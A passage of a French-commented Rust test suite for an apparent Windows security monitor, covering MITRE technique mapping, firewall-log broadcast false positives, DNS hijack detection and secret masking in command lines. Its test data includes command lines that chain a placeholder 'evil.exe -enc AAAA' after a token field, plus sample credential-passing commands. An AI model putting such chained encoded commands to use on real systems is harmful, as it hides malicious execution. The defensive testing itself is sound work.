    for (t, id) in [("tache", "T1053.005"), ("service", "T1543.003"), ("pilote", "T1543.003"), ("wmi", "T1546.003"),
                    ("dossier-demarrage", "T1547.001"), ("winlogon", ""), ("ifeo", ""), ("appinit", ""), ("autre", "")] {
        assert_eq!(technique_entree(t), id, "{t}");
    }
}

/// RES-002, RES-003 et DNS-001 : la technique observée seulement
#[test]
fn audit_p1_reseau_technique_observee() {
    for (regle, attendu) in [("RES-002", "T1071.001"), ("RES-003", "T1071.001"), ("DNS-001", "T1071.004")] {
        assert_eq!(crate::mitre::identifiants_de_regle(regle, ""), [attendu], "{regle}");
    }
}

// ---------------------------------------------------------------- faux positifs de l'export d'alertes (RES-005, DNS-002)

/// Diffusion dirigée du réseau local d'après le préfixe lu sur la carte ; aucune pour /31 et /32
#[test]
fn res005_diffusion_dirigee() {
    use crate::parefeu::diffusion_dirigee;
    let ip = |s: &str| s.parse::<Ipv4Addr>().unwrap();
    assert_eq!(diffusion_dirigee(ip("192.168.56.10"), 24), Some(ip("192.168.56.255")));
    assert_eq!(diffusion_dirigee(ip("10.0.0.5"), 8), Some(ip("10.255.255.255")));
    assert_eq!(diffusion_dirigee(ip("10.0.0.5"), 30), Some(ip("10.0.0.7")));
    assert_eq!(diffusion_dirigee(ip("10.0.0.5"), 0), Some(ip("255.255.255.255")));
    assert_eq!(diffusion_dirigee(ip("10.0.0.5"), 31), None);
    assert_eq!(diffusion_dirigee(ip("10.0.0.5"), 32), None);
    assert_eq!(diffusion_dirigee(ip("10.0.0.5"), 200), None);
}

/// FP-1 : diffusion émise par le poste lui-même (source : une de ses adresses, n'importe quelle plage ; destination :
/// diffusion ou multidiffusion) : jamais une exposition. Une monodiffusion depuis une adresse du poste, ou une
/// diffusion venue d'une autre source, ne sont pas écartées
#[test]
fn res005_diffusion_du_poste() {
    use crate::parefeu::diffusion_du_poste;
    let ip = |s: &str| s.parse::<std::net::IpAddr>().unwrap();
    let propres = [(ip("203.0.113.10"), 24u8), (ip("192.168.56.10"), 24), (ip("2001:db8::10"), 64)];
    for (source, destination) in [("203.0.113.10", "203.0.113.255"), ("203.0.113.10", "255.255.255.255"), ("203.0.113.10", "224.0.0.251"),
                                  ("192.168.56.10", "192.168.56.255"), ("2001:db8::10", "ff02::fb")] {
        assert!(diffusion_du_poste(&ip(source), &ip(destination), &propres), "{source} vers {destination}");
    }
    for (source, destination) in [("203.0.113.10", "203.0.113.20"), ("203.0.113.10", "192.168.56.10"), ("2001:db8::10", "2001:db8::20"),
                                  ("203.0.113.10", "203.0.112.255"), ("203.0.113.11", "203.0.113.255"), ("203.0.113.11", "255.255.255.255"),
                                  ("198.51.100.9", "224.0.0.251"), ("2001:db8::11", "ff02::fb")] {
        assert!(!diffusion_du_poste(&ip(source), &ip(destination), &propres), "{source} vers {destination}");
    }
    assert!(!diffusion_du_poste(&ip("203.0.113.10"), &ip("255.255.255.255"), &[]), "adresses du poste illisibles : rien n'est écarté");
    // Préfixe /32 lu sur la carte : seule la diffusion générale et la multidiffusion restent reconnues
    let hote = [(ip("203.0.113.10"), 32u8)];
    assert!(!diffusion_du_poste(&ip("203.0.113.10"), &ip("203.0.113.255"), &hote));
    assert!(diffusion_du_poste(&ip("203.0.113.10"), &ip("255.255.255.255"), &hote));
}

/// FP-1, journal du pare-feu : diffusions NetBIOS, mDNS et découverte de jeux acceptées, émises par le poste depuis son
/// adresse sur un commutateur virtuel interne (publique au sens du service) : aucune alerte. Restent des alertes
/// Critiques : la même adresse du poste en monodiffusion, et une autre source publique vers la diffusion
#[test]
fn res005_journal_sans_les_diffusions_du_poste() {
    use crate::parefeu::{ContexteExposition, LecteurJournal};
    let propre: std::net::IpAddr = "203.0.113.10".parse().unwrap();
    let ctx = ContexteExposition { ecoute_tcp: Default::default(), udp_dynamique: (49152, 65535), pid_service: 4000, propres: vec![(propre, 24)] };
    let d = dossier_test("exposition-diffusions");
    let f = d.join("pfirewall.log");
    std::fs::write(&f, "#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path pid\n").unwrap();
    let mut lecteur = LecteurJournal::sur_fichier(f.clone());
    use std::io::Write;
    let mut o = std::fs::OpenOptions::new().append(true).open(&f).unwrap();
    for l in [
        "2026-01-01 10:00:01 ALLOW UDP 203.0.113.10 203.0.113.255 137 137 78 - - - - - - - RECEIVE 4",
        "2026-01-01 10:00:02 ALLOW UDP 203.0.113.10 203.0.113.255 138 138 201 - - - - - - - RECEIVE 4",
        "2026-01-01 10:00:03 ALLOW UDP 203.0.113.10 224.0.0.251 5353 5353 120 - - - - - - - RECEIVE 3000",
        "2026-01-01 10:00:04 ALLOW UDP 203.0.113.10 255.255.255.255 27036 27036 300 - - - - - - - RECEIVE 3100",
        "2026-01-01 10:00:05 ALLOW UDP 203.0.113.10 192.168.0.10 5000 3000 60 - - - - - - - RECEIVE 3200",
        "2026-01-01 10:00:06 ALLOW UDP 203.0.113.20 203.0.113.255 137 3001 78 - - - - - - - RECEIVE 4",
    ] {
        writeln!(o, "{l}").unwrap();
    }
    drop(o);
    let alertes = lecteur.lire(&|_| String::new(), &ctx);
    let raisons: Vec<String> = alertes.iter().map(|a| a.raisons.clone()).collect();
    assert_eq!(alertes.len(), 2, "{raisons:?}");
    assert!(alertes.iter().all(|a| a.regle == "RES-005" && a.niveau == "Critique"), "{raisons:?}");
    assert!(alertes.iter().any(|a| a.raisons.contains("203.0.113.10") && a.port == 3000), "monodiffusion depuis une adresse du poste : {raisons:?}");
    assert!(alertes.iter().any(|a| a.raisons.contains("203.0.113.20") && a.port == 3001), "diffusion d'une autre source : {raisons:?}");
    let _ = std::fs::remove_dir_all(&d);
}

fn origine_filtrage(id: &str, ns4: &str, ns6: &str, dns4: &[&str], dns6: &[&str]) -> crate::filtrage_cartes::OrigineCarte {
    crate::filtrage_cartes::OrigineCarte {
        id: id.into(), nom: format!("carte {id}"), ns4: ns4.into(), ns6: ns6.into(),
        dns4: dns4.iter().map(|s| s.to_string()).collect(), dns6: dns6.iter().map(|s| s.to_string()).collect(),
    }
}

/// FP-3 : le filtrage de domaines règle une carte sur « 127.0.0.1, serveurs d'origine » puis la rend : ces
/// changements, identiques à ce que le filtrage a enregistré et appliqué, sont des événements, jamais DNS-002
#[test]
fn dns002_reglage_du_filtrage_evenement() {
    use crate::dns_surveillance::{changements_dns, Constat};
    let est_evenement_filtrage = |c: &[Constat]| c.len() == 1 && matches!(&c[0], Constat::Evenement(t) if t.contains("filtrage de domaines de deR4Tizer"));
    // Origine DHCP : activation, puis remise au DHCP (événement : serveur non statique)
    let o = [origine_filtrage("{A}", "", "", &["192.168.0.1"], &[])];
    let dhcp = [carte_dns("{A}", 6, "192.168.0.1", &["192.168.0.1"], false)];
    let active = [carte_dns("{A}", 6, "192.168.0.1", &["127.0.0.1", "192.168.0.1"], true)];
    let c = changements_dns(&dhcp, &active, &o);
    assert!(est_evenement_filtrage(&c) && alertes_dns(&c).is_empty(), "activation");
    let c = changements_dns(&active, &dhcp, &o);
    assert!(alertes_dns(&c).is_empty() && c.len() == 1, "remise au DHCP");
    // Avec IPv6 (::1 puis serveur d'origine), dans l'ordre de relevé de Windows
    let o6 = [origine_filtrage("{A}", "", "", &["192.168.0.1"], &["fd00::1"])];
    let active6 = [carte_dns("{A}", 71, "192.168.0.1", &["::1", "fd00::1", "127.0.0.1", "192.168.0.1"], true)];
    let avant6 = [carte_dns("{A}", 71, "192.168.0.1", &["fd00::1", "192.168.0.1"], false)];
    assert!(est_evenement_filtrage(&changements_dns(&avant6, &active6, &o6)), "activation IPv4 et IPv6");
    // Origine statique : activation puis remise à l'identique
    let os = [origine_filtrage("{A}", "192.168.0.53", "", &["192.168.0.53"], &[])];
    let statique = [carte_dns("{A}", 6, "192.168.0.1", &["192.168.0.53"], true)];
    let active_s = [carte_dns("{A}", 6, "192.168.0.1", &["127.0.0.1", "192.168.0.53"], true)];
    assert!(est_evenement_filtrage(&changements_dns(&statique, &active_s, &os)), "activation, origine statique");
    assert!(est_evenement_filtrage(&changements_dns(&active_s, &statique, &os)), "remise, origine statique");
    // Origine mixte, IPv4 automatique et IPv6 statique (ns6 non vide) : activation puis remise des deux familles
    let om = [origine_filtrage("{A}", "", "fd00::53", &["192.168.0.1"], &["fd00::53"])];
    let origine_m = [carte_dns("{A}", 6, "192.168.0.1", &["fd00::53", "192.168.0.1"], true)];
    let active_m = [carte_dns("{A}", 6, "192.168.0.1", &["::1", "fd00::53", "127.0.0.1", "192.168.0.1"], true)];
    assert!(est_evenement_filtrage(&changements_dns(&origine_m, &active_m, &om)), "activation, origine mixte");
    assert!(est_evenement_filtrage(&changements_dns(&active_m, &origine_m, &om)), "remise, origine mixte");
}

/// FP-3, négatifs : 127.0.0.1 réglé par un autre programme reste DNS-002 (sans filtrage, filtrage sur une autre carte,
/// jeu de serveurs différent de celui que le filtrage applique), et une famille changée vers un serveur étranger
/// pendant le filtrage aussi, même si l'autre famille reste sur la boucle ou quitte la boucle comme prévu (échec fermé,
/// relecture de #326, D2, S326-01)
#[test]
fn dns002_boucle_locale_par_un_tiers_alerte() {
    use crate::dns_surveillance::changements_dns;
    let avant = [carte_dns("{A}", 6, "192.168.0.1", &["192.168.0.1"], false)];
    let tiers = [carte_dns("{A}", 6, "192.168.0.1", &["127.0.0.1"], true)];
    assert_eq!(alertes_dns(&changements_dns(&avant, &tiers, &[])).len(), 1, "sans filtrage");
    let o = [origine_filtrage("{A}", "", "", &["192.168.0.1"], &[])];
    assert_eq!(alertes_dns(&changements_dns(&avant, &tiers, &o)).len(), 1, "127.0.0.1 seul : pas le réglage du filtrage");
    let autre = [carte_dns("{A}", 6, "192.168.0.1", &["127.0.0.1", "203.0.113.9"], true)];
    assert_eq!(alertes_dns(&changements_dns(&avant, &autre, &o)).len(), 1, "secours différent de l'origine");
    let ailleurs = [origine_filtrage("{B}", "", "", &["192.168.0.1"], &[])];
    let comme_filtrage = [carte_dns("{A}", 6, "192.168.0.1", &["127.0.0.1", "192.168.0.1"], true)];
    assert_eq!(alertes_dns(&changements_dns(&avant, &comme_filtrage, &ailleurs)).len(), 1, "filtrage enregistré pour une autre carte");
    let pirate = [carte_dns("{A}", 6, "192.168.0.1", &["198.18.0.53"], true)];
    assert_eq!(alertes_dns(&changements_dns(&comme_filtrage, &pirate, &o)).len(), 1, "après le filtrage, un serveur étranger alerte");
    // Contournement des relectures : origine IPv4 statique, IPv6 automatique ; un tiers pose un serveur IPv6 étranger,
    // l'IPv4 reste sur la boucle
    let ox = [origine_filtrage("{A}", "192.168.0.53", "", &["192.168.0.53"], &["fd00::1"])];
    let active = [carte_dns("{A}", 6, "192.168.0.1", &["::1", "fd00::1", "127.0.0.1", "192.168.0.53"], true)];
    let detournee = [carte_dns("{A}", 6, "192.168.0.1", &["2001:db8:bad::53", "127.0.0.1", "192.168.0.53"], true)];
    assert_eq!(alertes_dns(&changements_dns(&active, &detournee, &ox)).len(), 1, "famille automatique détournée");
    // La même, avec l'IPv4 rendue comme prévu au même relevé
    let detournee_rendue = [carte_dns("{A}", 6, "192.168.0.1", &["2001:db8:bad::53", "192.168.0.53"], true)];
    assert_eq!(alertes_dns(&changements_dns(&active, &detournee_rendue, &ox)).len(), 1, "famille automatique détournée à la remise");
    // Origine mixte avec ns6 réglé : l'IPv4 automatique détournée à la remise alerte aussi
    let om = [origine_filtrage("{A}", "", "fd00::53", &["192.168.0.1"], &["fd00::53"])];
    let active_m = [carte_dns("{A}", 6, "192.168.0.1", &["::1", "fd00::53", "127.0.0.1", "192.168.0.1"], true)];
    let rendue_m = [carte_dns("{A}", 6, "192.168.0.1", &["fd00::53", "198.18.0.53"], true)];
    assert_eq!(alertes_dns(&changements_dns(&active_m, &rendue_m, &om)).len(), 1, "origine mixte, IPv4 détournée");
}

/// Valeur fictive des essais de la suite de #324 : aucun de ses morceaux de 3 caractères n'apparaît ailleurs dans les
/// lignes d'essai (les messages d'assertion ne montrent jamais le texte masqué : numéro de cas ou longueur seulement)
const JETON_ESSAI: &str = "Qv3EXAMPLEw8";

fn fuite_du_jeton(texte: &str) -> bool {
    (0..JETON_ESSAI.len() - 2).any(|i| texte.contains(&JETON_ESSAI[i..i + 3]))
}

/// Écarts du masquage, tous les cas lus avant l'échec : une ligne par cas faux (attendu exact, puis masquage stable)
fn ecarts_de_masquage(cas: &[(&str, &str)]) -> Vec<String> {
    let mut ecarts = Vec::new();
    for (ligne, attendu) in cas {
        let m = crate::commun::masquer_secrets(ligne);
        if m != *attendu {
            ecarts.push(format!("{ligne} → {m} (attendu {attendu})"));
        }
        if crate::commun::masquer_secrets(attendu) != *attendu {
            ecarts.push(format!("masquage instable : {attendu}"));
        }
    }
    ecarts
}

/// Audit du 2026-11-29 (D-6) : la valeur d'un en-tête Authorization est masquée jusqu'au guillemet fermant s'il est cité
/// (guillemets échappés compris), et le mot qui suit un schéma inconnu s'il ne l'est pas ; schéma connu, variable et
/// expression PowerShell, option et adresse qui suivent gardés
#[test]
fn audit_d_6_autorisation_masquee() {
    let mut ecarts = ecarts_de_masquage(&[
        (r#"curl -H "Authorization: ApiKey S3cret" https://h/"#, r#"curl -H "Authorization: ***" https://h/"#),
        (r#"curl -H "Authorization: Bearer S3cret" https://h/"#, r#"curl -H "Authorization: Bearer ***" https://h/"#),
        (r#"curl -H "X-Authorization: ApiKey S3cret" https://h/"#, r#"curl -H "X-Authorization: ***" https://h/"#),
        (r#"curl -H "Authorization: Snowflake Token=\"S3cret\"" https://h/"#, r#"curl -H "Authorization: ***" https://h/"#),
        (r#"curl -H "Authorization: OAuth a=\"b\", oauth_signature=\"S3cret\"" https://h/"#, r#"curl -H "Authorization: ***" https://h/"#),
        (r#"curl -H "Authorization: Digest username=\"u\", response=\"S3cret\"" https://h/"#, r#"curl -H "Authorization: Digest ***" https://h/"#),
        (r#"curl -H "Authorization: Bearer \"S3cret\"" https://h/"#, r#"curl -H "Authorization: Bearer ***" https://h/"#),
        (r#"irm https://h/ -Headers @{Authorization="ApiKey `"S3cret`" fin"; X="y"}"#, r#"irm https://h/ -Headers @{Authorization="***"; X="y"}"#),
        (r#"curl -d "{\"Authorization\": \"OAuth k=\\\"S3cret\\\"\"}" https://h/"#, r#"curl -d "{\"Authorization\": \"***\"}" https://h/"#),
        ("Authorization: ApiKey S3cret fin", "Authorization: *** *** fin"),
        (r#"curl -H "Authorization: Bearer $jeton" https://h/"#, r#"curl -H "Authorization: Bearer $jeton" https://h/"#),
        (r#"curl -H "Authorization: ApiKey $(Get-Content f) x" https://h/"#, r#"curl -H "Authorization: *** $(Get-Content f) x" https://h/"#),
        ("x Authorization: S3cret --verbose", "x Authorization: *** --verbose"),
        ("x Authorization: S3cret https://h/", "x Authorization: *** https://h/"),
        ("Authorization: Bearer", "Authorization: Bearer"),
        ("authorization facile", "authorization facile"),
    ]);
    let mut essais = 0;
    for schema in ["ApiKey", "SSWS", "Bot", "Splunk", "OAuth", "Key", "GenieKey", "PVEAPIToken"] {
        for ligne in [format!(r#"curl -H "Authorization: {schema} S3cretJeton" https://h/"#),
                      format!(r#"curl -H 'Proxy-Authorization: {schema} S3cretJeton' https://h/"#),
                      format!(r#"irm https://h/ -Headers @{{Authorization="{schema} S3cretJeton"; X="y"}}"#),
                      format!(r#"{{"Authorization": "{schema} S3cretJeton"}}"#),
                      format!(r#"curl -d "{{\"Authorization\": \"{schema} S3cretJeton\"}}" https://h/"#),
                      format!("Authorization: {schema} S3cretJeton")] {
            let m = crate::commun::masquer_secrets(&ligne);
            if m.contains("S3cretJeton") || crate::commun::masquer_secrets(&m) != m {
                ecarts.push(format!("{ligne} → {m}"));
            }
            essais += 1;
        }
    }
    assert_eq!(essais, 48);
    assert!(ecarts.is_empty(), "{}", ecarts.join("\n"));
    torturer_texte(r#"curl -H "Authorization: ApiKey é\"x" 'proxy-authorization= "Digest a=\"b\" `"c`" $(x"#, &mut |s| {
        let _ = crate::commun::masquer_secrets(s);
    });
}

/// Audit du 2026-11-29 (D-20) : valeur à blancs d'un paramètre ou d'une variable, masquée jusqu'au guillemet de l'argument,
/// au « ; » d'une chaîne de connexion (blanc avant le nom admis), ou en entier quand la valeur est citée
#[test]
fn audit_d_20_valeurs_a_blancs_masquees() {
    let ecarts = ecarts_de_masquage(&[
        (r#"cmd /c set "DB_PASSWORD=my pass phrase" && app.exe"#, r#"cmd /c set "DB_PASSWORD=***" && app.exe"#),
        (r#"app --connection "Server=.;User Id=sa;Password=P4ss word;""#, r#"app --connection "Server=.;User Id=sa;Password=***;""#),
        (r#"app --connection "Server=.; Password=P4ss word;""#, r#"app --connection "Server=.; Password=***;""#),
        (r#"app --connection "Server=.; Password=P4ss word""#, r#"app --connection "Server=.; Password=***""#),
        (r#"app --connection "Server=.;Password='P4ss word';X=1""#, r#"app --connection "Server=.;Password=***;X=1""#),
        (r#"app password="a b" suite"#, "app password=*** suite"),
        ("app token='a b' suite", "app token=*** suite"),
        (r#"app "token=un deux" suite"#, r#"app "token=***" suite"#),
        ("a;password=x & echo fin", "a;password=*** & echo fin"),
        (r#"app "a;password=" & echo fin "x""#, r#"app "a;password=" & echo fin "x""#),
        (r#"app "token=$jeton" suite"#, r#"app "token=$jeton" suite"#),
    ]);
    assert!(ecarts.is_empty(), "{}", ecarts.join("\n"));
    torturer_texte(r#"app "é; Password=b c;token='d e'" "A_TOKEN=x \"y" password=\"z é\" fin"#, &mut |s| {
        let _ = crate::commun::masquer_secrets(s);
    });
}

/// Relecture de #337 : jamais masquer moins qu'avant D-6 et D-20. Secret d'un schéma connu qui commence par - / & ou
/// contient ://, outil dont les options portent un secret après un en-tête, guillemet fermant, guillemets croisés
#[test]
fn masquage_d_6_jamais_moins_qu_avant() {
    let ecarts = ecarts_de_masquage(&[
        ("x Authorization: Bearer -S3cret fin", "x Authorization: Bearer *** fin"),
        (r#"curl -H " Authorization: Basic /S3cret==" https://h/"#, r#"curl -H " Authorization: Basic ***" https://h/"#),
        (r#"curl -H "X-Authorization: Bearer -S3cret" https://h/"#, r#"curl -H "X-Authorization: Bearer ***" https://h/"#),
        ("{Authorization: Bearer /S3cret}", "{Authorization: Bearer ***}"),
        ("x Authorization: Basic &S3cret fin", "x Authorization: Basic *** fin"),
        ("x Authorization: Bearer a://S3cret fin", "x Authorization: Bearer *** fin"),
        ("env AUTHORIZATION=abc curl -u admin:S3cret https://h/", "env AUTHORIZATION=*** curl -u admin:*** https://h/"),
        ("env AUTHORIZATION=abc mysql -pS3cret base", "env AUTHORIZATION=*** mysql -p*** base"),
        ("env AUTHORIZATION=abc net user bob S3cret", "env AUTHORIZATION=*** net user bob ***"),
        ("env AUTHORIZATION=abc schtasks /create /ru a /rp S3cret", "env AUTHORIZATION=*** schtasks /create /ru a /rp ***"),
        ("x Authorization: abc curl -u admin:S3cret https://h/", "x Authorization: *** curl -u admin:*** https://h/"),
        ("x Authorization: abc (schtasks) /create /ru a /rp S3cret", "x Authorization: *** (schtasks) /create /ru a /rp ***"),
        (r"x Authorization: abc C:\W\net.exe user bob S3cret", r"x Authorization: *** C:\W\net.exe user bob ***"),
        ("x Authorization: abc b&schtasks /create /ru a /rp S3cret", "x Authorization: *** ***&schtasks /create /ru a /rp ***"),
        ("x Authorization: abc ConvertTo-SecureString S3cret", "x Authorization: *** ConvertTo-SecureString ***"),
        (r"psexec -u Authorization:a \\srv -p S3cret cmd", r"psexec -u Authorization:*** \\srv -p *** cmd"),
        (r#"findstr "Authorization:" f.txt & curl -H "X: y" -u a:S3cret"#, r#"findstr "Authorization:" *** & curl -H "X: y" -u a:***"#),
        (r#"findstr "x Authorization:" f.txt & curl -H "X: y" -u a:S3cret"#, r#"findstr "x Authorization:" *** & curl -H "X: y" -u a:***"#),
        (r#""Authorization: Foo x\schtasks" /ru a /rp S3cret"#, r#""Authorization: ***" /ru a /rp ***"#),
        (r#""A_TOKEN=x B_TOKEN='y" S3cret'"#, r#""A_TOKEN=***"#),
    ]);
    assert!(ecarts.is_empty(), "{}", ecarts.join("\n"));
}

/// Relecture de #337 : aucune zone ajoutée pour un guillemet jamais fermé, un guillemet fermant, un séparateur de commandes
/// ou « = » sans guillemet : la commande qui suit reste lisible
#[test]
fn masquage_d_6_commande_qui_suit_lisible() {
    let ecarts = ecarts_de_masquage(&[
        (r#"findstr "Authorization:" f.txt | powershell -File z.ps1"#, r#"findstr "Authorization:" *** | powershell -File z.ps1"#),
        ("cmd /c echo 'token=x & evil.exe -enc AAAA", "cmd /c echo 'token=*** & evil.exe -enc AAAA"),
        (r#"cmd /c echo "A_TOKEN=x & evil.exe -enc AAAA"#, r#"cmd /c echo "A_TOKEN=*** & evil.exe -enc AAAA"#),
        (r#"cmd /c echo "Authorization: ApiKey x & evil.exe -enc AAAA"#, r#"cmd /c echo "Authorization: *** x & evil.exe -enc AAAA"#),
        ("cmd /c echo Authorization='x & evil.exe -enc AAAA", "cmd /c echo Authorization='*** & evil.exe -enc AAAA"),
        ("echo \"token=x\r\nevil.exe -enc AAAA \"fin\"", "echo \"token=***\r\nevil.exe -enc AAAA \"fin\""),
        ("env AUTHORIZATION=abc evil.exe -enc AAAA", "env AUTHORIZATION=*** evil.exe -enc AAAA"),
        ("x Authorization:a|evil.exe -enc AAAA", "x Authorization:*** -enc AAAA"),
        ("tool d'Arc token=x 'b' & evil.exe", "tool d'Arc token=*** 'b' & evil.exe"),
    ]);
    assert!(ecarts.is_empty(), "{}", ecarts.join("\n"));
}

/// Relecture de #337 : coût linéaire des zones ajoutées (D-6, D-20), pire cas de chaque branche (32 768 caractères, sous
/// 50 ms en release ; même seuil que `masquer_jetons_cout_lineaire`)
#[test]
fn masquage_d_6_cout_lineaire() {
    let mut lents = Vec::new();
    for motif in ["\"Authorization: ", ";password=x ", "\"A_TOKEN=x ", "Authorization:a -", "Authorization:", "Authorization:a b ",
                  "\"'Authorization: x y ", "\\\"Authorization: x ", "password=\"a b\" ", ";password='", ";   ", "\\\\\\\"", "\"'", "Authorization:\\"] {
        for tete in ["", "\"Authorization: ", "\"token="] {
            let l: String = format!("{tete}{}", motif.repeat(32_768 / motif.len() + 1)).chars().take(32_767).chain(['"']).collect();
            let meilleur = (0..5).map(|_| {
                let t = std::time::Instant::now();
                std::hint::black_box(crate::commun::masquer_secrets(std::hint::black_box(&l)));
                t.elapsed()
            }).min().unwrap_or_default();
            eprintln!("masquage_d_6, {tete}{motif} : {meilleur:?}");
            if meilleur >= std::time::Duration::from_millis(50) {
                lents.push(format!("{tete}{motif} : {meilleur:?}"));
            }
        }
    }
    assert!(lents.is_empty(), "{lents:?}");
}

/// Revue de #324, A324-1 : jetons d'authentification HTTP et d'API (en-tête Authorization de curl -H ou
/// Invoke-WebRequest -Headers, options -Token / --token, paramètres token= / access_token= / api_key= d'une adresse ou
/// d'un argument, variables d'environnement *_TOKEN, *_SECRET, *_API_KEY, adresse https://<jeton>@hôte) : masqués,
/// le contexte gardé ; mots ordinaires (--tokenizer, tokens.txt, Authorization sans valeur) inchangés
#[test]
fn masquer_secrets_jetons_http() {
    use crate::commun::{masquer_secrets, MASQUE};
    let j = JETON_ESSAI;
    let cas: Vec<(String, &str)> = vec![
        (format!(r#"curl -H "Authorization: Bearer {j}" https://exemple.test/api"#), "Authorization: Bearer "),
        (format!(r#"curl -H "Authorization: Basic {j}" https://exemple.test/api"#), "Authorization: Basic "),
        (format!("curl -H 'authorization: bearer {j}' https://exemple.test/api"), "https://exemple.test/api"),
        (format!(r#"curl --header "Proxy-Authorization: Basic {j}" https://exemple.test/"#), "Proxy-Authorization: Basic "),
        (format!(r#"curl -H "Authorization: {j}" https://exemple.test/"#), "Authorization: "),
        (format!(r#"Invoke-WebRequest -Uri https://exemple.test/ -Headers @{{Authorization="Bearer {j}"}}"#), "-Headers @{Authorization=\"Bearer "),
        (format!("Invoke-RestMethod https://exemple.test/ -Headers @{{'Authorization' = 'Basic {j}'}} -Method Get"), "-Method Get"),
        (format!(r#"{{"Authorization": "Bearer {j}"}}"#), "Bearer "),
        (format!("gh auth login --token {j} --hostname exemple.test"), "--hostname exemple.test"),
        (format!("outil --token={j} --verbose"), "--verbose"),
        (format!("Connect-Outil -Token {j} -Force"), "-Force"),
        (format!("Connect-Outil -Token:{j} -Force"), "-Token:"),
        (format!("Connect-AzAccount -AccessToken {j} -AccountId a"), "-AccountId a"),
        (format!("Publish-Module -Name M -NuGetApiKey {j}"), "-Name M"),
        (format!("outil --api-key {j} x"), "--api-key "),
        (format!("outil --api-key={j} x"), "--api-key="),
        (format!("curl https://exemple.test/f?token={j}&x=1"), "&x=1"),
        (format!("curl \"https://exemple.test/f?a=1&access_token={j}\""), "?a=1&access_token="),
        (format!("curl https://exemple.test/f?api_key={j}"), "api_key="),
        (format!("curl https://exemple.test/f?apikey={j}#ancre"), "#ancre"),
        (format!("curl https://exemple.test/f?api-key={j}"), "api-key="),
        (format!("curl https://compte.blob.exemple.test/c/f?sv=2022&sig={j}"), "sv=2022"),
        (format!("outil token={j} suite"), " suite"),
        (format!("outil /chemin/token={j}/x"), "/chemin/token="),
        (format!("set GITHUB_TOKEN={j}&& gh repo list"), "gh repo list"),
        (format!("$env:NPM_TOKEN='{j}'; npm publish"), "npm publish"),
        (format!("export CLIENT_SECRET=\"{j}\""), "CLIENT_SECRET="),
        (format!("MON_OUTIL_API_KEY={j} outil"), " outil"),
        (format!("set AWS_SECRET_ACCESS_KEY={j}"), "AWS_SECRET_ACCESS_KEY="),
        (format!("set DB_PASSWORD={j}"), "DB_PASSWORD="),
        (format!("git clone https://{j}@exemple.test/depot.git"), "@exemple.test/depot.git"),
        (format!("git clone HTTP://{j}@exemple.test/depot.git"), "HTTP://"),
    ];
    for (i, (ligne, garde)) in cas.iter().enumerate() {
        let m = masquer_secrets(ligne);
        assert!(!fuite_du_jeton(&m), "jeton encore présent, cas {i}");
        assert!(m.contains(garde), "contexte perdu, cas {i}");
        assert!(m.contains(MASQUE), "cas {i}");
        assert!(masquer_secrets(&m) == m, "masquage stable, cas {i}");
    }
    // Mots ordinaires : inchangés
    for (i, ligne) in ["python train.py --tokenizer bert --max_tokens=512", "type tokens.txt", "echo Authorization",
                       "Authorization:", "Authorization: Bearer", "outil -Token", "outil --token", "outil --token $jeton",
                       r#"Invoke-WebRequest https://exemple.test/ -Headers @{Authorization="Bearer $jeton"}"#,
                       "git clone ssh://git@exemple.test/depot.git", "curl https://exemple.test/f?page=2&tri=nom",
                       "set TOKEN_FILE=c:\\x.txt", "set MY_TOKEN_PATH=x", "outil mytoken=abc", "https://exemple.test/a@b",
                       "mailto:nom@exemple.test", "git clone https://exemple.test/depot.git"].iter().enumerate() {
        assert!(masquer_secrets(ligne) == *ligne, "ligne ordinaire modifiée, cas {i}");
    }
    // Règle 4 : bords
    for bord in ["Authorization", "Authorization:\"", "authorization=", "token=", "?token=", "X_TOKEN=", "X_TOKEN='", "X_TOKEN=\"",
                 "https://@", "http://@h", "--token=", "-Token:", "é_TOKEN=é", "Authorization: Basic é"] {
        let _ = masquer_secrets(bord);
    }
}

/// Revue de #324, A324-7 : un mot entre guillemets jamais fermé est masqué jusqu'à la fin de la ligne (de l'argument)
#[test]
fn masquer_secrets_guillemet_non_ferme() {
    use crate::commun::masquer_secrets;
    let j = JETON_ESSAI;
    let cas = [
        format!("curl -u 'admin:{j}"),
        format!("curl -u 'admin:{j} {j}"),
        format!("curl -u \"admin:{j} {j}"),
        format!("PGPASSWORD='{j}"),
        format!("PGPASSWORD='{j} {j}"),
        format!("$env:SSHPASS=\"{j} {j}"),
        format!("outil -Password '{j} {j}"),
        format!("outil -Password \"{j} {j}"),
        format!("outil --password=\"{j} {j}"),
        format!("mysql -u root -p'{j} {j}'"),
        format!("mysql -u root -p'{j} {j}"),
        format!("7z a -p\"{j} {j}\" a.7z"),
        format!("set GITHUB_TOKEN='{j} {j}"),
        format!("curl -H \"Authorization: Bearer {j}"),
        format!("cmd /c \"schtasks /s srv /u a /p {j}"),
        format!("powershell -c \"New-LocalUser x -Password '{j} {j}"),
        format!("net use \\\\srv\\c \"{j} {j}"),
    ];
    for (i, ligne) in cas.iter().enumerate() {
        let m = masquer_secrets(ligne);
        assert!(!fuite_du_jeton(&m), "jeton encore présent, cas {i}");
        assert!(masquer_secrets(&m) == m, "masquage stable, cas {i}");
    }
    // Fin de la ligne : la ligne suivante est lue pour elle-même, ses secrets masqués, son texte ordinaire gardé
    let m = masquer_secrets(&format!("PGPASSWORD='{j}\r\nschtasks /s srv /u a /p {j}\r\necho fin"));
    assert!(!fuite_du_jeton(&m) && m.ends_with("\r\necho fin"), "lignes suivantes, {} caractères", m.len());
    let m = masquer_secrets(&format!("echo 'ouvert\r\nnet user bob {j}"));
    assert!(!fuite_du_jeton(&m) && m.starts_with("echo 'ouvert\r\n"), "guillemet ouvert sur la ligne précédente, {} caractères", m.len());
}

/// Revue de #324, A324-1 et A324-7 : les nouvelles règles gardent un coût linéaire (pire cas de chaque règle, 32 768
/// caractères, sous 50 ms en release ; même seuil que `masquer_secrets_cout_lineaire`)
#[test]
fn masquer_jetons_cout_lineaire() {
    let pieges = [("authorization", "Authorization: ".repeat(2200)), ("authorization bearer", "Authorization: Bearer ".repeat(1500)),
        ("token=", "?token=".repeat(4700)), ("_TOKEN=", "A_TOKEN=".repeat(4100)), ("_TOKEN=' ouvert", "A_TOKEN='".repeat(3700)),
        ("https://a@", "https://a@".repeat(3300)), ("_", "_".repeat(32_768)), ("guillemets ouverts", "'a ".repeat(11_000)),
        ("lignes", "'a\r\n".repeat(8200)), ("--token", "--token x ".repeat(3300))];
    let mut lents = Vec::new();
    for (nom, l) in pieges {
        let l: String = l.chars().take(32_768).collect();
        let meilleur = (0..5).map(|_| {
